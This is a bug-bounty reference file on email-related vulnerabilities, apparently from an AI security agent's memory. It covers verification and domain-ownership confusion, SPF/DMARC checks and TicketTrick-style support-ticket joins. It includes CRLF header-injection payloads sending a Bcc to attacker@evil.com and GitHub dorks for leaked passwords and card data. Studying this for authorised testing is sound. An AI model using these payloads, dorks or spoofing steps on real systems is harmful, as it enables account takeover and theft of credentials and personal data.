# Email as a Trust Boundary — vuln-class knowledge base

> Distilled 2026-11-09 from skills2 corpus + writeups corpus. Reference material only —
> NOT a confirmed finding. Promote any specific instance through the normal Exploitability
> Gate (AGENTS.md §10) before reporting.
>
> Sources: skills2 `tips from twitter/` + `tips from twitter_/` (raw bug-bounty tips, mined
> below), `Jire Vulnerability/jire.md` (Jira SSRF/XSS via email-adjacent admin surfaces),
> writeups index #516-519 (`email-related`, ngalongc-bug-bounty-reference — titles only, body
> stubs: "How I could have mass uploaded from every Flickr account", "I got emails - G Suite
> Vulnerability", "Slack Yammer Takeover by using TicketTrick", "This domain is my domain - G
> Suite A record vulnerability"), #353/#401 (stored XSS in email areas). `skills2/email/` was
> checked and is a CLI email-client productivity skill (himalaya), not vuln content — nothing
> folded in from it.

## Attacker Model

Email address is usually a weaker identity proof than the app treats it as. Three independent
trust failures recur across unrelated apps:
1. **Verification-state confusion** — the app treats "has an email on file" as equivalent to
   "owns and controls that inbox," without re-proving control at the moment it matters (role
   change, password reset, 2FA recovery, billing change).
2. **Domain-ownership confusion** — an app auto-provisions org/workspace access to anyone who
   proves control of *an* email at the domain, without proving they control the whole domain
   (G Suite/Workspace A-record and MX-based auto-join flows; TicketTrick-style support systems).
3. **Email content as an injection sink** — notification/invite/contact-form emails rendered as
   HTML, or email headers built by string-concatenating user input.

## Testing Checklist

- [ ] Can you change the account email WITHOUT re-verifying the new address, or does the old
      session/token remain valid to perform sensitive actions during the unverified window?
- [ ] Race the email-change endpoint against a read of "current verified email" — see
      `memory/targets/race-condition.md` for the single-packet technique; this is the exact
      TOCTOU class the GitLab CVE-2022-4037 case study hit.
- [ ] Register with `victim+anything@gmail.com` / `victim.anything@gmail.com` (dot/plus
      canonicalization) to see if an allowlist/uniqueness check treats it as a different account
      from `victim@gmail.com`, or if it silently delivers to the same inbox (useful for bypassing
      "one account per email" or "no personal addresses" filters).
- [ ] Any SaaS feature that auto-joins/grants org access based on email *domain* (not a verified
      domain-ownership proof): can you join with any `@victimcorp.com` address you don't actually
      control (sent-but-not-received, catch-all, shared alias)? Cross-check DNS: `dig MX
      victimcorp.com`, `dig TXT victimcorp.com` (SPF) — a domain with no MX / parked MX, or an
      A-record pointing at an unclaimed cloud IP, is a takeover primitive for the whole
      email-identity chain feeding this app (see `memory/targets/subdomain-takeover.md`).
- [ ] **TicketTrick pattern**: does the target's support/helpdesk integrate with the SaaS you're
      targeting such that opening a ticket with a `@victimcorp.com`-looking `From:` (spoofed, or
      from an unclaimed address at a domain you control) gets you added to a Slack/Yammer/Workspace
      instance, or lets you reply-to-join a private channel? Walk every "reply by email to join /
      comment / approve" flow and ask what actually authenticates the reply.
- [ ] Email header injection: any field reflected into a `To:`/`Cc:`/`Bcc:`/`Subject:`/`Reply-To:`
      header (contact forms, "share this" / "email a friend", invite flows) — try CRLF injection
      to add headers or additional recipients: `victim@test.com%0d%0aBcc:attacker@evil.com`.
- [ ] HTML email rendering: if a username/comment/profile field is echoed into a transactional
      email as HTML, test stored-XSS payloads the same way as a web stored-XSS surface, but
      confirm the webmail client that will render it (many strip `<script>` but not `onerror=`
      on markdown-rendered attachments, or honor `<style>`-based exfil). Confirmed shape from
      writeups: stored XSS in email areas lands the same way as stored XSS anywhere else — the
      email body is just another stored-content sink.
- [ ] SPF/DKIM/DMARC posture on the target's own sending domain (relevant when the finding is
      "we can spoof a password-reset/notification email as this company" rather than app-level):
      `dig TXT target.com` for `v=spf1 ... -all` (hard fail) vs `~all` (soft fail, spoofable) vs
      missing entirely; `dig TXT _dmarc.target.com` for `p=reject`/`p=quarantine`/`p=none`/missing.
      A missing/`p=none` DMARC + weak/absent SPF on a domain that sends security-sensitive mail
      (password reset, invoices, MFA codes) is a phishing-enablement finding, not RCE-tier, but
      reportable on programs that scope it.
- [ ] GitHub/public-repo recon for leaked target credentials near email/identity systems: dork
      `org:target pwd OR pass OR passwd OR password`, `"target. atlassian" pwd`, `"target. okta"
      pwd`, `"Jira. target" pwd` (skills2 tips_twitter Tip 29) — email/SSO credential leaks chain
      directly into account takeover.
- [ ] CSV/export leaks containing email+PII: GitHub dork `org:company extension:csv admin` for
      files containing cc number/cvv/email/phone (skills2 tips_twitter Tip 17).

## Technique / Payload Library

```
# Plus/dot canonicalization probe
victim+test1@gmail.com   victim+test2@gmail.com   victim.test@gmail.com   → same inbox, different "unique" account?

# Header-injection probe (contact form / invite-a-friend field)
test@test.com%0d%0aBcc:attacker@evil.com
test@test.com%0ABcc:attacker@evil.com

# DNS posture check for spoofability
dig MX victimcorp.com
dig TXT victimcorp.com          # SPF record and strength (-all vs ~all vs none)
dig TXT _dmarc.victimcorp.com   # DMARC policy

# TicketTrick probe (conceptual — needs the actual support/helpdesk integration in scope)
1. Find a "contact support" / "submit a ticket" form that creates a ticket visible to staff.
2. Set the ticket's reply-to / From to an address at the target domain you don't control.
3. Reply to the resulting notification email from an address you DO control, or from an open
   relay/catch-all at that domain, and see if the SaaS treats the reply as authenticated as the
   original sender (classic TicketTrick → Slack/Yammer/Workspace seat grant).
```

## Known False-Positive Patterns

- A plus-addressed/dot-variant email landing in the same inbox is expected Gmail behavior, not a
  bug by itself — only a finding if it breaks a *security* control (uniqueness enforcement for
  rate-limiting, "one free trial per email," 2FA-recovery binding).
- SPF `~all` (soft fail) alone is not automatically reportable on most programs — check the
  program's scope/policy on DMARC/SPF findings before treating this as more than Informational.
- A contact-form header-injection attempt that gets silently stripped/escaped by the mail library
  (e.g. PHPMailer post-CVE-2016-10033 patch) is not a finding — confirm the injected header
  actually appears in the sent message's raw source.

## Evidence Requirements

- For header injection: the raw outgoing email source (via a mail-trap/Mailtrap/Collaborator SMTP
  capture or your own controlled inbox) showing the injected header actually present.
- For TicketTrick/domain-join bugs: proof you joined/accessed the target org from an email you do
  not legitimately control, with the exact reply/ticket mechanics captured.
- For stored-XSS-in-email: the rendered email in an actual mail client (not just the raw HTML)
  showing the payload executing, since many clients sanitize independently of the sending app.

## Related Writeups

- `email-related-slack-yammer-takeover-by-using-tickettrick` — canonical TicketTrick case; title
  only in the processed corpus, re-derive the technique from the pattern above if a target exposes
  a similar support-ticket-to-SaaS-seat integration.
- `email-related-this-domain-is-my-domain-g-suite-a-record-vulnerability` and
  `email-related-i-got-emails-g-suite-vulnerability` — G Suite/Workspace domain-ownership
  auto-provisioning bugs; re-test the DNS-ownership checklist item above on any target offering
  "join your company's workspace automatically" by email domain.
- `cross-site-scripting-xss-stored-xss-in-the-heart-of-the-russian-email-provider`,
  `cross-site-scripting-xss-xss-at-hubspot-and-in-email-areas` — stored XSS surfaces specifically
  inside email-rendering UIs; cross-ref `memory/targets/xss.md`.

## Sources

- skills2: `tips from twitter/tips_twitter_P2.md`, `tips from twitter_/tips_twitter.md`,
  `Jire Vulnerability/jire.md`, `email/` (checked, not vuln content).
- writeups/index.md entries #353, #401, #502, #516-519, #740.
- Cross-refs: `memory/targets/account-takeover.md`, `memory/targets/race-condition.md`,
  `memory/targets/subdomain-takeover.md`, `memory/targets/xss.md`.
